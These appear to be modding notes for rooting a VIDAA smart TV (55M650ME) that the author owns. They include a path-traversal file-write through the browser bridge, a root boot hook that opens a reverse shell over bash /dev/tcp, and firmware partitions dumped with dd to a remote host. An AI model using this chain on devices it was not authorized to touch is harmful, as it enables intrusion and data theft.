# 55M650ME V0000.09.09C.P0930 (55M650ME) — modding notes

Notes for anyone taking this unit further. The write proof, the root chain,
the firmware dump and the resolver change have all been **applied** on this
set; the ad/telemetry edits and the native Home install are the open items.

## 1. The write primitive — what actually works

`fileWrite` through the Browser bridge, mode 6 (`/APPS/` base), `writedata`
carrying the content:

```js
HiUtils_createRequest("fileWrite", {
  path: "../var/local/<file>",   // flat path: the parent must already exist
  mode: 6,
  writedata: "<content>"
})
// -> { ret: true, msg: "success" }
```

Traps, all measured here:

- **The key is `writedata`.** Other names (`data`, `content`) are rejected.
- **Parent directories are not created.** `../var/local/newdir/f.txt` →
  `ENOENT` on the resolved path `/APPS/../var/local/newdir/f.txt`. Write
  into a directory that already exists (`../var/local/` does).
- **`fileRead` of a directory returns `EISDIR`, not an error** — that is
  itself a usable existence probe for a directory.
- **No `fileDelete`, no `fileRename`.** A scratch file can be emptied
  (overwrite with empty content) but not unlinked. Plan the teardown
  accordingly, or delete it later from a root shell.
- **A written file can survive a reboot unflushed** — the
  [43E7HQ](../../43E7HQ/V0000.09.09G.P0930/README.md) record shows a
  write followed by a quick mains pull landing as a **0-byte** file. Wait a
  couple of minutes (or `sync` once you have a shell) before pulling power.

## 2. The root chain — done on this unit

**As done on 2026-12-08:** the hook was staged through the bridge and the
owner power-cycled the set. The staged hook ran as uid 0 at ~45 s of
uptime and opened a reverse `/bin/sh` over bash `/dev/tcp` to the owner
host (`192.168.0.12:5555`). Hook v3 adds a third channel: the
**vidaa-su** daemon — a static armv7 musl Rust binary (439 660 bytes) on
TCP 2323, allowed only from `192.168.0.0/24` by an iptables ACCEPT that
the hook re-applies at every boot.

The hook on the unit is **v8** now. It starts the `vidaa-su` daemon and the
`vidaa-adblocker` filter by their **current** names — v5 still named the
pre-rename paths, so at every boot its own sections found neither and the
lanes came up from the hardening loop instead. The file-bridge command slot
is gone (its files were deleted), and the daemon's pidfile is **not** deleted
before the launch any more: the daemon guards that itself, and deleting it
first threw the guard away. See findings 25.

The two services are started by **their own** boot files — `vidaa-su` and
`vidaa-adblocker` each ship one (`scripts/tv-service.sh`) — and the hook
and the hardening loop only call them. That is the `rc.local` entry the two
projects document, in the one form this firmware allows: `/etc` is a
read-only `squashfs`, so `rc.local` cannot be edited and the stock boot
script only offers `/var/local/otaTest.sh`.

Three traps that cost real time here:

- **`grep` exits 0 on this firmware** even with no match, so never branch
  on `grep -q`; the hook reads `Uid:` out of `/proc/self/status` with a
  `read` loop instead.
- **A DNS query built in a bash command substitution loses every NUL byte.**
  The packet has to be written straight to the socket; captured in a
  variable it arrives malformed and the server answers NOTIMP (rcode 4).
- **One blocking read wedges the whole reverse channel.** The channel is a
  single shell, so a `dd` waiting on a silent UDP peer stops every command
  behind it. The su daemon's per-connection shells are the way out of that
  (kill the blocked reader, the channel reconnects by itself).

The TV also has **no `id` and no `uname`** — but it ships **Toybox 0.8.8**
as a multicall binary at `/openbox/bin/toybox_selinux` with ~170 applets that
the firmware only partly symlinked. Linking the missing ones into
`/var/local/bin` (appended to `PATH`, so the firmware binaries still win)
gives the TV `id`, `uname`, `wc`, `tr`, `od`, `nc`, `netstat`, `host`,
`wget` and the rest.

The stock hook is in place and idle: `rc.local` lines 105-109 run
`/var/local/otaTest.sh` as root when the file exists. Steps:

1. Read `/proc/mounts` first — if `/var/local` is mounted `noexec`, the
   hook's `chmod +x` + exec fails with `EACCES` and the chain needs
   another staging path.
2. Write `/var/local/otaTest.sh` through the bridge. The canonical payload
   is [tools/otaTest-hook.sh](../../../../tools/otaTest-hook.sh) — keep the
   installer's copy and that template in sync. **That template is the 50A
   family's hook** (dropbear, telnetd, the alvidaa-bridge); this unit has no
   dropbear and runs its **own** hook instead — the `vidaa-su` daemon, the
   `vidaa-adblocker` filter and the reverse channel. Every rename of those
   two projects has to reach that file too, or the boot quietly does less
   than its log says (findings 25).
   - This unit's own hook is in the tree as
     [tools/alvidaa-tv/boot-hook.sh](../../../../tools/alvidaa-tv/boot-hook.sh)
     (the copy with scrubbed addresses; the live one on the TV carries the
     real ones). It starts the `vidaa-su` daemon, the `vidaa-adblocker`
     filter, the hardening loop and the daemon switch.
   - It expects an **armv7 (EABI5)** static Dropbear plus a BusyBox, fetched
     over `bash /dev/tcp` from a host on the LAN. This machine currently
     has **no** `arm-linux-musleabihf` cross toolchain, so the payload has
     to be built elsewhere or the chain has to run without Dropbear (a plain
     reverse shell over `bash /dev/tcp` is enough for a one-shot root
     command batch — see
     [tools/tvroot_runner.py](../../../../tools/tvroot_runner.py)).
3. Reboot. The hook runs at roughly 6 s of uptime, before the clock is set.
4. Confirm uid 0 from `/proc/$$/status` (this build has no `id` applet —
   the 43E7HQ record lists `id`, `tr`, `df`, `readlink`, `pgrep`,
   `sort`, `uniq`, `od` as absent).
5. **Teardown:** delete `/var/local/otaTest.sh` (and anything it started),
   then reboot. A kill-switch file `/var/local/hook.off` is honoured by the
   canonical hook and disarms it without editing the script.

Never write `/var/local/hook.off` as a substitute for removing the hook
file — it stops the hook but leaves the root code on disk.

## 3. Firmware dump — done on this unit

**As done on 2026-12-08:** all **42 partitions, 3.61 GiB**, dumped
read-only over the reverse channel in 183 s (~22 MB/s) and hashed
individually. The partition table, the filesystem types and the mount map
are in finding 05 (*firmware map and debloat*) and
[firmware-map.json](firmware-map.json); the images, the extracted trees and
the decompiled JS live under `firmware/55M650ME/V0000.09.09C.P0930/` in the
working tree (private by design — `firmware/*` is gitignored).

The method that worked, one partition at a time:

```sh
# on the TV
dd if=/dev/mmcblk0pN bs=1048576 2>/dev/null
# on the host: read exactly /sys/class/block/mmcblk0pN/size * 512 bytes
```

The repo method, from a root shell on the TV:

```sh
dd if=/dev/mmcblk0pNN > /dev/tcp/<host>/5555
```

with a listener on the host (`nc -l 5555 > mmcblk0pNN.bin`). The reference
unit dumped 41/42 partitions and byte-verified each against
`/proc/partitions`; the partition list itself comes from
`/proc/partitions`, so read that first rather than guessing the numbers —
the numbering is unit-specific.

Reads of `/dev/mmcblk*` are explicitly permitted by the `raw-emmc` rule in
[tools/launcher-host/never-touch.json](../../../../tools/launcher-host/never-touch.json)
("Dumps read them; nothing ever writes one"). Writes are forbidden.

Two traps from the reference record: the large staging partition (p42 on the
50A51HUV) **kills sustained reads** around the 937-943 MB band — chunk it —
and a hung read can drop the SSH session outright.

## 4. Ad and telemetry removal

Two layers, and the **first one alone does not work** on this family.

- **DNS layer.** Pointing the TV's resolver at a filtering resolver only
  binds for lookups that go through the system resolver.
- **DoH evasion layer — NOT present on this unit.** The sibling builds
  ship `/APPS/domain/domain_list.json` with `dohServers` pointing at
  Google and `dohDomains: ["vidaahub.com"]`. **On this unit both keys are
  empty strings**, and a grep of the whole firmware for `secure_dns` /
  `dns_over_https` / `doh` matches only four `axios.min.js.map` files. The
  map is fetched from the cloud and rewritten at runtime; this build's copy
  carries no DoH configuration, so **the system resolver is authoritative
  for every lookup the TV makes**. That is what makes L1 stick here — see
  finding 05 (*firmware map and debloat*) §3.

  The REJECT rules are still applied as a backstop (Google's DoH endpoints
  by IP, `:443` and `:853`), because the map is refetched and a later copy
  could carry a DoH bootstrap.

So the deployed shape here is: the resolver on **AdGuard DNS default**
(`94.140.14.14` / `94.140.15.15` — the plain-DNS face of
`https://dns.adguard-dns.com/dns-query`, with ad blocking and safe search),
plus the four REJECT rules from the root shell:

```sh
iptables -I OUTPUT 1 -p tcp -d 8.8.8.8 --dport 443 -j REJECT
iptables -I OUTPUT 1 -p tcp -d 8.8.4.4 --dport 443 -j REJECT
iptables -I OUTPUT 1 -p tcp -d 8.8.8.8 --dport 853 -j REJECT
iptables -I OUTPUT 1 -p tcp -d 8.8.4.4 --dport 853 -j REJECT
```

IP-based only: a hostname match (`-m string`) cuts the owner's own
sessions. The
[50A51HUV](../../50A51HUV/09.01O.P0813/findings/09-endpoints.md) record
measured 447 DoH bootstrap attempts to `8.8.8.8:443` in 26 hours even with
telemetry switched off, and the
[55E7QTUK](../../55E7QTUK/V0000.09.09D.P1001/findings/08-ad-removal.md)
record has the deployed host-by-host variant (resolve, then REJECT the v4
address).

**Do not put the family-protection pair back.** The resolver was first
pinned to AdGuard DNS *family protection* (`94.140.14.15` /
`94.140.15.16`), and that broke the YouTube app: family protection answers
`www.youtube.com` and `youtubei.googleapis.com` with a CNAME to
`restrictmoderate.youtube.com` — Google's *restricted* page — so the app
loaded no feed, no account and no history, and it looked like it started
fresh every time (measured on the TV, 2026-12-11). The default pair serves
the real hosts and still blocks ads; the family's adult-content filter is
the part that is given up, for the whole TV. The app's own state files
were the other half of that failure: it ran as uid 321 and could not read
or write a root-owned state file.

The tiered host list for a resolver is in
[the curated policy](https://github.com/SGNight/vidaa-adblocker/blob/main/policy/adguard-blocklist.txt), and
the "KEEP ALLOWED" section matters: `ota-tv.vidaahub.com` (firmware
updates), `vidaa-base-auth*` (auth), the `geo-bas*`/`time-bas*` hosts,
the image proxy and the voice family must still resolve or the TV loses
function.

Note also that `/APPS/domain/domain_list.json` is **itself writable** through
the bridge (uid 314, mode 6) and is the file that names all of the above —
poisoning it is a second lever, but it is md5-stamped and re-fetched at
runtime, so it is a weaker control than the network layer.

## 5. Pairing gap for this brand

`server/pair.py` hardcodes the brand `his`; Toshiba units need
`brand=tos` and otherwise get `rc=135` (recorded in the
[50C350LS](../../50C350LS/V0000.09.09M.P1124/README.md) guide). That blocks the launcher
lane's MQTT watcher on this brand, not the file-bridge lane.
